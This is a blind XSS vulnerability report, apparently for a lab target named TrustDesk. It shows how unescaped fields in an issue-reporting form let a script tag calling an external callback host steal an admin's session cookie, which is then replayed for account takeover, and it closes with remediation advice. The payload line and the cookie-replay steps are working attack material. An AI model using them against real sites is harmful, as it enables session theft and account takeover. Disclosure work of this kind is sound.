## Title
Blind XSS - TrustDesk

## Description
**Affected URL:** https://trustdesk[.]pwnedbox.site/

**Affected Parameter / Field:** `Report title`, `Reported URL`, `What happened?`, and `Evidence & context` (Issue Reporting Form)  

**Vulnerability Type:** Blind Cross-Site Scripting (Blind XSS) -> Admin Account Takeover

A **Blind Cross-Site Scripting (XSS)** vulnerability exists across multiple input fields (**Report title**, **Reported URL**, **What happened?**, and **Evidence & context**) of the public issue reporting form (`https://trustdesk[.]pwnedbox.site/report.php`). While the `Your name` field is properly HTML-encoded, user-supplied input submitted in the report details is stored in the backend database and rendered unescaped inside the administrative case review page (`/admin/view.php?id=<ID>`).

Because the `PHPSESSID` session cookie lacks the `HttpOnly` flag and the application fails to sanitize HTML tags or enforce a Content Security Policy, an unauthenticated attacker can inject an external script payload (`<sCRipT src=...>`) that executes automatically when a staff member or administrator reviews the case—exfiltrating the administrator's session cookie and enabling **full administrative account takeover**.

## Steps to Reproduce
1. Navigate to `https://trustdesk[.]pwnedbox.site/report.php`, fill in valid details for **Username / profile** and **Your email**, enter `'"><sCRipT src="https://xss[.]report/c/{account_name}"></sCRipT>` into **Report title**, **Reported URL**, **What happened?**, and **Evidence & context**, and click **Submit report**.
2. Log in to the staff/admin portal (`https://trustdesk[.]pwnedbox.site/admin/login.php`) and open the submitted case in the **Review queue** (`/admin/view.php?id=1`).
3. Observe on `xss[.]report` that the Blind XSS callback fires immediately, capturing the admin URL, screenshot, and non-`HttpOnly` `PHPSESSID` cookie (`d0a6690691edbeaac1752e6305c01ab4`).
4. In an unauthenticated browser session, replace the `PHPSESSID` cookie value via DevTools (`Application -> Cookies`) with the captured admin `PHPSESSID` and navigate to `https://trustdesk[.]pwnedbox.site/admin/index.php` to confirm full administrative access.

## POC (Proof of Concept)
**1. Submit report form with payload in input fields**

<img width="1598" height="816" alt="image" src="https://github.com/user-attachments/assets/ad84ffe1-ba96-44cd-9f0d-3fb9102e3984" />


**2. Log in as admin and view the submitted case**

<img width="1600" height="775" alt="image" src="https://github.com/user-attachments/assets/43079c51-f4a7-4fca-8875-20585fbab4a0" />


**3. See that admin's cookie has been captured via xss.report**

<img width="1600" height="819" alt="image" src="https://github.com/user-attachments/assets/cc067f59-3c21-4595-bf7f-fc13f19dfa59" />



**4. Use cookie of admin in normal user's browser session**

<img width="1600" height="756" alt="image" src="https://github.com/user-attachments/assets/c782d9a8-f8a2-45ce-b65d-0e266231c981" />


**5. Observe admin account takeover**

<img width="1600" height="751" alt="image" src="https://github.com/user-attachments/assets/45d25745-2021-4817-945b-4eac38016a1a" />


## Impact
An unauthenticated external attacker can achieve **full administrative account takeover** without needing prior credentials or user interaction beyond normal administrative workflow (reviewing incoming Trust & Safety reports). Successful exploitation allows an attacker to:
* Steal active administrator session cookies (`PHPSESSID`) and hijack privileged admin console sessions.
* View, modify, update, or resolve all confidential Trust & Safety cases and user reports.
* Deface the website or pivot to further server-side attacks from the authenticated admin panel.

## Remediation
* **Apply Consistent Output Encoding:** Encode all user-supplied issue report fields (`Report title`, `Reported URL`, `What happened?`, `Evidence & context`, etc.) using HTML entity encoding (`<` to `&lt;`, `>` to `&gt;`, `"` to `&quot;`, `'` to `&#x27;`)—matching the encoding already applied to the `Your name` field—before rendering them inside `/admin/view.php` and `/admin/index.php`.
* **Set `HttpOnly` and `Secure` Cookie Flags:** Configure the `PHPSESSID` session cookie with `HttpOnly`, `Secure`, and `SameSite=Strict` (or `Lax`) attributes so sensitive session tokens cannot be read via `document.cookie`.
* **Implement Content Security Policy (CSP):** Configure a strict `Content-Security-Policy` HTTP response header (e.g., `default-src 'self'; script-src 'self'`) to block unauthorized external script domains and inline JavaScript execution.
